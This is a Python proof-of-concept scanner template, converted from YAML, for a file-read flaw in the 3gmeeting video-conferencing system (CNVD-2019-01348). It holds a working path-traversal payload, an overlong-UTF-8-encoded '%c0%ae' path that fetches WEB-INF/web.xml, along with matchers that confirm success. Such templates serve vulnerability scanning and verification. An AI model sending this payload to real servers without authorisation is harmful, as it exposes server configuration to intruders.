# -*- coding: utf-8 -*-
# POC: 3gmeeting fileRead  [severity: medium]
# 源文件: 3gmeeting-fileRead.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': '3gmeeting-file',
 'info': {'name': '3gmeeting fileRead',
          'author': 'Str1am',
          'severity': 'medium',
          'description': '3gmeeting视讯系统/%c0%ae/WEB-INF/web.xml文件下载漏洞',
          'reference': 'https://www.cnvd.org.cn/flaw/show/CNVD-2019-01348',
          'tags': '3gmeeting,file_read'},
 'requests': [{'method': 'GET',
               'path': ['{{BaseURL}}/%c0%ae/WEB-INF/web.xml'],
               'matchers-condition': 'and',
               'matchers': [{'type': 'status', 'status': [200]},
                            {'type': 'word',
                             'words': ['<servlet-mapping>'],
                             'part': 'body',
                             'condition': 'and'}]}]}
